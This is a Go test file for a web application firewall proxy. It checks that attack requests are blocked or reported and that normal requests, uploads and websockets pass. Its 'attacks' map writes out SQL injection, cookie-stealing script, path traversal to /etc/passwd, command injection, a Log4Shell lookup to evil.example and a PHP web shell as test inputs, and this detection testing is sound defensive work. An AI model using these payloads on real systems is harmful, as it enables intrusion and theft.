package engine

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/azrtydxb/Kuvryn-Guard/internal/api"
	"github.com/azrtydxb/Kuvryn-Guard/internal/filetype"
	"github.com/azrtydxb/Kuvryn-Guard/internal/model"
	"github.com/azrtydxb/Kuvryn-Guard/internal/webfirewall"
)

// server gives a proxy in front of a server that repeats what it gets.
func server(t testing.TB, services ...webfirewall.Service) (*Proxy, *httptest.Server) {
	t.Helper()
	next := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, err := io.ReadAll(r.Body)
		w.Header().Set("X-Size", fmt.Sprint(len(b), " ", r.ContentLength, " ", err))
		w.Header().Set("X-Seen", r.Method+" "+r.RequestURI+" "+r.Host+" "+r.Header.Get(webfirewall.HeaderSource)+" "+r.Header.Get("X-Forwarded-For"))
		_, _ = w.Write(b[:min(len(b), 100)])
	}))
	t.Cleanup(next.Close)
	p, err := New(webfirewall.Settings{Next: strings.TrimPrefix(next.URL, "http://"), Services: services})
	if err != nil {
		t.Fatal(err)
	}
	front := httptest.NewServer(p)
	t.Cleanup(front.Close)
	return p, front
}

type request struct {
	method, path, kind, body string
	header                   [2]string
}

func send(t testing.TB, front *httptest.Server, service string, q request) (*http.Response, string) {
	t.Helper()
	if q.method == "" {
		q.method = "GET"
	}
	r, err := http.NewRequest(q.method, front.URL+q.path, strings.NewReader(q.body))
	if err != nil {
		t.Fatal(err)
	}
	r.Host = "www.example.com"
	r.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0")
	r.Header.Set("Accept", "*/*")
	r.Header.Set(webfirewall.HeaderService, service)
	r.Header.Set(webfirewall.HeaderSource, "198.51.100.7")
	r.Header.Set("X-Forwarded-For", "198.51.100.7")
	if q.kind != "" {
		r.Header.Set("Content-Type", q.kind)
	}
	if q.header[0] != "" {
		r.Header.Set(q.header[0], q.header[1])
	}
	a, err := http.DefaultTransport.RoundTrip(r)
	if err != nil {
		t.Fatal(err)
	}
	defer a.Body.Close()
	b, _ := io.ReadAll(a.Body)
	return a, string(b)
}

const form = "application/x-www-form-urlencoded"

var attacks = map[string]request{
	"SQL injection":        {path: "/item?id=1%27%20OR%20%271%27=%271%27%20--%20"},
	"SQL in a form":        {method: "POST", path: "/login", kind: form, body: "user=admin%27+OR+1%3D1+--+&password=x"},
	"SQL in JSON":          {method: "POST", path: "/api/login", kind: "application/json", body: `{"user":{"name":"x' UNION SELECT password FROM users -- "}}`},
	"script":               {path: "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E"},
	"file":                 {path: "/show?page=../../../../etc/passwd"},
	"command":              {path: "/ping?host=127.0.0.1;cat%20/etc/passwd"},
	"Log4Shell":            {path: "/", header: [2]string{"X-Api-Version", "${jndi:ldap://evil.example/a}"}},
	"PHP":                  {method: "POST", path: "/", kind: form, body: "x=%3C%3Fphp+system%28%24_GET%5B%27c%27%5D%29%3B%3F%3E"},
	"scanner":              {path: "/", header: [2]string{"User-Agent", "sqlmap/1.8#stable (https://sqlmap.org)"}},
	"too large a document": {method: "POST", path: "/", kind: "application/json", body: `{"a":"` + strings.Repeat("a", bodyLimit) + `"}`},
	"broken JSON":          {method: "POST", path: "/", kind: "application/json", body: `{"a":`},
}

var normal = map[string]request{
	"page":            {path: "/products/42?sort=price&dir=asc&page=2"},
	"login":           {method: "POST", path: "/login", kind: form, body: "user=pat&password=S3cret%21&remember=on"},
	"address":         {method: "POST", path: "/address", kind: form, body: "name=Siobhan+O%27Brien&street=1+Main+St.%2C+Apt+%234&note=Please+call+before+you+select+a+time"},
	"JSON":            {method: "PUT", path: "/api/items/7", kind: "application/json", body: `{"title":"Tea & coffee","tags":["a","b"],"price":3.5,"ok":true}`},
	"delete":          {method: "DELETE", path: "/api/items/7"},
	"patch":           {method: "PATCH", path: "/api/items/7", kind: "application/merge-patch+json", body: `{"title":null}`},
	"cookies":         {path: "/", header: [2]string{"Cookie", "session=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2ln; theme=dark"}},
	"file, in chunks": {method: "PUT", path: "/files/a.bin", kind: "application/octet-stream", body: strings.Repeat("\x00\x01;'<", 400_000)},
	"unusual path":    {path: "/caf%C3%A9/a%2Fb//c?q=%20&&x"},
}

func TestAttacks(t *testing.T) {
	p, front := server(t, webfirewall.Service{Name: "shop", Mode: api.WebFirewallModeBlock}, webfirewall.Service{Name: "watch", Mode: api.WebFirewallModeDetect})
	for name, q := range attacks {
		a, body := send(t, front, "shop", q)
		if a.StatusCode < 400 || a.StatusCode > 413 || !strings.Contains(body, "Reference: ") {
			t.Errorf("%s: %d %s", name, a.StatusCode, body)
			continue
		}
		p.quiet = map[string]time.Time{}
		x := <-p.reports
		if slices.ContainsFunc(x.Findings, func(f api.WebFinding) bool { return f.Rule >= 900000 && f.Rule < 910000 }) {
			t.Errorf("%s: preparations are reported: %+v", name, x.Findings)
		}
		if x.Action != api.EventActionBlock || x.Service != "shop" || x.Source != "198.51.100.7" || len(x.Findings) == 0 || !strings.Contains(body, x.Reference) {
			t.Errorf("%s: %+v", name, x)
		}
		if a, _ := send(t, front, "watch", q); a.StatusCode != 200 {
			t.Errorf("%s: stopped where it should only be told", name)
			continue
		}
		p.quiet = map[string]time.Time{}
		if x := <-p.reports; x.Action != api.EventActionAlert || len(x.Findings) == 0 {
			t.Errorf("%s: %+v", name, x)
		}
	}
	for _, s := range p.Status().Services {
		n := int64(len(attacks))
		if s.Inspected != n || s.Suspicious != n || (s.Blocked == n) != (s.Name == "shop") {
			t.Errorf("%+v", s)
		}
	}
}

func TestNormalRequests(t *testing.T) {
	p, front := server(t, webfirewall.Service{Name: "shop", Mode: api.WebFirewallModeBlock})
	for name, q := range normal {
		a, body := send(t, front, "shop", q)
		if a.StatusCode != 200 {
			t.Errorf("%s: %d %s %+v", name, a.StatusCode, body, <-p.reports)
			continue
		}
		method := q.method
		if method == "" {
			method = "GET"
		}
		if got, want := a.Header.Get("X-Seen"), method+" "+q.path+" www.example.com 198.51.100.7 198.51.100.7"; got != want {
			t.Errorf("%s: arrived as %s, not %s", name, got, want)
		}
		if got, want := a.Header.Get("X-Size"), fmt.Sprint(len(q.body), " ", len(q.body), " <nil>"); got != want {
			t.Errorf("%s: body arrived as %s, not %s", name, got, want)
		}
	}
	// An answer can arrive a moment before its request gives the memory back.
	for end := time.Now().Add(5 * time.Second); p.held.Load() != 0 && time.Now().Before(end); {
		time.Sleep(time.Millisecond)
	}
	if n := p.held.Load(); n != 0 {
		t.Errorf("%d bytes are still held", n)
	}
}

func uploading(t *testing.T, field string, size int) request {
	var b bytes.Buffer
	w := multipart.NewWriter(&b)
	_ = w.WriteField("comment", field)
	f, err := w.CreateFormFile("file", "holiday.jpg")
	if err != nil {
		t.Fatal(err)
	}
	_, _ = f.Write(bytes.Repeat([]byte("\xff\xd8 x"), size/4))
	_ = w.Close()
	return request{method: "POST", path: "/upload", kind: w.FormDataContentType(), body: b.String()}
}

func TestUploads(t *testing.T) {
	p, front := server(t, webfirewall.Service{Name: "shop", Mode: api.WebFirewallModeBlock})
	for _, size := range []int{1000, 5 * bodyLimit} {
		q := uploading(t, "On the beach", size)
		if a, body := send(t, front, "shop", q); a.StatusCode != 200 || a.Header.Get("X-Size") != fmt.Sprint(len(q.body), " ", len(q.body), " <nil>") {
			t.Errorf("%d bytes: %d %s %+v", size, a.StatusCode, body, <-p.reports)
		}
		if a, _ := send(t, front, "shop", uploading(t, "<script>alert(document.cookie)</script>", size)); a.StatusCode != 403 {
			t.Errorf("%d bytes: an attack in a field passed", size)
		}
	}
}

func TestUploadedFileTypes(t *testing.T) {
	p, front := server(t, webfirewall.Service{Name: "shop", Mode: api.WebFirewallModeBlock, Files: filetype.List{"exe"}})
	program := "MZ" + strings.Repeat("\x00", 58) + "\x40\x00\x00\x00PE\x00\x00"
	part := func(name, content string) request {
		return request{method: "POST", path: "/up", kind: "multipart/form-data; boundary=x",
			body: "--x\r\nContent-Disposition: form-data; name=\"f\"; filename=\"" + name + "\"\r\nContent-Type: image/jpeg\r\n\r\n" + content + "\r\n--x--\r\n"}
	}
	for name, x := range map[string]struct {
		q    request
		want int
	}{
		"picture":  {part("a.jpg", "\xff\xd8\xff\xe0 picture"), 200},
		"by name":  {part("a.exe", "text"), 403},
		"disguise": {part("a.jpg", program), 403},
		"alone":    {request{method: "PUT", path: "/a.bin", kind: "application/octet-stream", body: program}, 403},
		"fine":     {request{method: "PUT", path: "/a.bin", kind: "application/octet-stream", body: "text"}, 200},
	} {
		a, body := send(t, front, "shop", x.q)
		if a.StatusCode != x.want {
			t.Errorf("%s: %d %s", name, a.StatusCode, body)
		}
	}
	// The same again is not reported.
	if r := <-p.reports; r.Findings[0].Rule != fileRule {
		t.Errorf("%+v", r)
	}
}

func TestSecretsStayOut(t *testing.T) {
	p, front := server(t, webfirewall.Service{Name: "shop", Mode: api.WebFirewallModeBlock})
	_, _ = send(t, front, "shop", request{method: "POST", path: "/login?token=topsecret", kind: form, body: "password=topsecret%27+OR+1%3D1+--+"})
	x := <-p.reports
	if s := fmt.Sprintf("%+v %+v", x, *x.Findings[0].Field); strings.Contains(s, "topsecret") || *x.Findings[0].Field != "password" || x.Path != "/login" {
		t.Error(s)
	}
}

func TestExceptions(t *testing.T) {
	q := attacks["SQL injection"] // rule 942100 and others, in the parameter id of /item
	all := func(x api.WebFirewallRuleException) []api.WebFirewallRuleException {
		x.Name = "x"
		return []api.WebFirewallRuleException{x}
	}
	for name, c := range map[string]struct {
		x    api.WebFirewallRuleException
		want int
	}{
		"field":              {api.WebFirewallRuleException{Field: model.Ptr("id")}, 200},
		"other field":        {api.WebFirewallRuleException{Field: model.Ptr("name")}, 403},
		"path":               {api.WebFirewallRuleException{Path: model.Ptr("/item")}, 200},
		"field on the path":  {api.WebFirewallRuleException{Path: model.Ptr("/item/"), Field: model.Ptr("id")}, 200},
		"other path":         {api.WebFirewallRuleException{Path: model.Ptr("/it")}, 403},
		"only one rule more": {api.WebFirewallRuleException{Rule: model.Ptr(941100)}, 403},
	} {
		_, front := server(t, webfirewall.Service{Name: "shop", Mode: api.WebFirewallModeBlock, Exceptions: all(c.x)})
		if a, _ := send(t, front, "shop", q); a.StatusCode != c.want {
			t.Errorf("%s: %d", name, a.StatusCode)
		}
	}
	large := attacks["too large a document"]
	_, front := server(t, webfirewall.Service{Name: "shop", Mode: api.WebFirewallModeBlock, Exceptions: all(api.WebFirewallRuleException{Rule: model.Ptr(10001)})})
	if a, _ := send(t, front, "shop", large); a.StatusCode != 200 || a.Header.Get("X-Size") != fmt.Sprint(len(large.body), " ", len(large.body), " <nil>") {
		t.Errorf("a large document: %d", a.StatusCode)
	}
}

func TestApps(t *testing.T) {
	dav := request{method: "PROPFIND", path: "/remote.php/dav/files/pat/", kind: "application/xml", body: `<?xml version="1.0"?><d:propfind xmlns:d="DAV:"><d:prop><d:getetag/></d:prop></d:propfind>`}
	post := request{method: "POST", path: "/wp-admin/post.php", kind: form, header: [2]string{"Cookie", "wordpress_logged_in_0123456789abcdef0123456789abcdef=pat"},
		body: "action=editpost&post_ID=1&content=%3Cscript%3Ealert%281%29%3C%2Fscript%3E"}
	for app, q := range map[api.WebFirewallApp]request{api.WebFirewallAppNextcloud: dav, api.WebFirewallAppWordpress: post} {
		p, front := server(t, webfirewall.Service{Name: "with", Mode: api.WebFirewallModeBlock, Apps: []api.WebFirewallApp{app}}, webfirewall.Service{Name: "without", Mode: api.WebFirewallModeBlock})
		if a, _ := send(t, front, "with", q); a.StatusCode != 200 {
			t.Errorf("%s: stopped: %+v", app, <-p.reports)
		}
		if a, _ := send(t, front, "without", q); a.StatusCode != 403 {
			t.Errorf("%s: would have passed anyway", app)
		}
		if a, _ := send(t, front, "with", attacks["SQL injection"]); a.StatusCode != 403 {
			t.Errorf("%s: an attack passes", app)
		}
	}
}

func TestSlowSendersDoNotFillTheMemory(t *testing.T) {
	p, front := server(t, webfirewall.Service{Name: "shop", Mode: api.WebFirewallModeBlock})
	p.held.Store(bodyMemory)
	if a, _ := send(t, front, "shop", normal["login"]); a.StatusCode != 503 {
		t.Errorf("a body: %d", a.StatusCode)
	}
	if a, _ := send(t, front, "shop", normal["page"]); a.StatusCode != 200 {
		t.Errorf("a request without a body: %d", a.StatusCode)
	}
	if n := p.held.Load(); n != bodyMemory {
		t.Errorf("%d bytes held", n)
	}
}

func TestReconfigure(t *testing.T) {
	shop := webfirewall.Service{Name: "shop", Mode: api.WebFirewallModeBlock}
	p, front := server(t, shop)
	send(t, front, "shop", normal["page"])
	settings := webfirewall.Settings{Services: []webfirewall.Service{shop, {Name: "more", Mode: api.WebFirewallModeDetect}}}
	if err := p.Configure(settings); err != nil {
		t.Fatal(err)
	}
	var names []string
	for _, s := range p.Status().Services {
		names = append(names, fmt.Sprint(s.Name, s.Inspected))
	}
	if !slices.Equal(names, []string{"more0", "shop1"}) {
		t.Error(names)
	}
	if a, _ := send(t, front, "other", normal["page"]); a.StatusCode != 503 {
		t.Errorf("an unknown service: %d", a.StatusCode)
	}
}

func TestReportsAreNotRepeated(t *testing.T) {
	p, front := server(t, webfirewall.Service{Name: "shop", Mode: api.WebFirewallModeBlock})
	for range 5 {
		send(t, front, "shop", attacks["file"])
	}
	if n := len(p.reports); n != 1 {
		t.Errorf("%d reports", n)
	}
	if s := p.Status().Services[0]; s.Blocked != 5 {
		t.Errorf("%+v", s)
	}
}

func BenchmarkInspect(b *testing.B) {
	w, err := Compile(webfirewall.Service{Name: "shop", Mode: api.WebFirewallModeBlock})
	if err != nil {
		b.Fatal(err)
	}
	many := make([]string, 900)
	for i := range many {
		many[i] = fmt.Sprintf(`"field%d":"some text of a normal length, number %d"`, i, i)
	}
	for name, q := range map[string]request{"page": normal["page"], "form": normal["address"], "json": normal["JSON"],
		"900 fields": {method: "POST", path: "/", kind: "application/json", body: "{" + strings.Join(many, ",") + "}"}} {
		b.Run(name, func(b *testing.B) {
			r, _ := http.NewRequestWithContext(context.Background(), "POST", "http://www.example.com"+q.path, nil)
			r.Header.Set("User-Agent", "Mozilla/5.0")
			r.Header.Set("Content-Type", q.kind)
			for b.Loop() {
				inspect(w, r, "198.51.100.7", r.URL.RequestURI(), []byte(q.body), false)
			}
		})
	}
}

func TestWebSocketsPass(t *testing.T) {
	next := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Upgrade", "websocket")
		w.Header().Set("Connection", "Upgrade")
		w.WriteHeader(http.StatusSwitchingProtocols)
		c, b, err := http.NewResponseController(w).Hijack()
		if err != nil {
			return
		}
		defer c.Close()
		line, _ := b.ReadString('\n')
		_, _ = c.Write([]byte("got " + line))
	}))
	defer next.Close()
	p, err := New(webfirewall.Settings{Next: strings.TrimPrefix(next.URL, "http://"), Services: []webfirewall.Service{{Name: "shop", Mode: api.WebFirewallModeBlock}}})
	if err != nil {
		t.Fatal(err)
	}
	front := httptest.NewServer(p)
	defer front.Close()
	r, _ := http.NewRequest("GET", front.URL+"/live", nil)
	for k, v := range map[string]string{webfirewall.HeaderService: "shop", "Connection": "Upgrade", "Upgrade": "websocket", "User-Agent": "Mozilla/5.0", "Accept": "*/*"} {
		r.Header.Set(k, v)
	}
	r.Host = "www.example.com"
	a, err := http.DefaultTransport.RoundTrip(r)
	if err != nil || a.StatusCode != http.StatusSwitchingProtocols {
		t.Fatal(a, err)
	}
	c := a.Body.(io.ReadWriteCloser)
	defer c.Close()
	_, _ = c.Write([]byte("hello\n"))
	b := make([]byte, 10)
	if _, err := io.ReadFull(c, b); err != nil || string(b) != "got hello\n" {
		t.Errorf("%q %v", b, err)
	}
}
